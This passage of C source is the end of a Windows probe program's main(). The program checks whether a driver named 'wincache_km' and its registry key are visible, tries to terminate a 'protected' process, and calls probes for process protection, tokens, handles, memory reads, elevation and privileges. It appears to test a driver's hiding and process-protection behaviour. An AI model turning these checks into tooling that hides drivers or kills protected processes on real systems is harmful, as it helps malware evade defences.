    printf("DRV_MODULE_VISIBLE=%d\n", driver_visible("wincache_km") ? 1 : 0);
    printf("REG_SVC_KEY_VISIBLE=%d\n", reg_key_exists("SYSTEM\\CurrentControlSet\\Services", "wincache_km") ? 1 : 0);
    reg_values("SYSTEM\\CurrentControlSet\\Services\\wincache_km\\Parameters");
    file_checks();
    if (target_pid) {
        HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, target_pid);
        DWORD oerr = GetLastError();
        printf("PROTECTED_PID=%lu OPEN_TERMINATE_OK=%d err=%lu\n", target_pid, p ? 1 : 0, oerr);
        if (p) {
            BOOL t = TerminateProcess(p, 1);
            printf("TERMINATE_CALL_OK=%d err=%lu\n", t ? 1 : 0, GetLastError());
            CloseHandle(p);
        }
    }
    if (ppl_pid) ppl_info(ppl_pid);
    if (hprobe_pid) hprobe(hprobe_pid);
    if (tok_pid) tok_probe(tok_pid);
    if (read_pid) read_probe(read_pid, read_addr, read_size);
    if (elev_pid) elev_probe(elev_pid);
    if (hget_pid) hget_probe(hget_pid, hget_acc);
    if (priv_pid) priv_probe(priv_pid, priv_bits);
    ioctl_status();
    aux_info();
    cid_info();
    return 0;
}
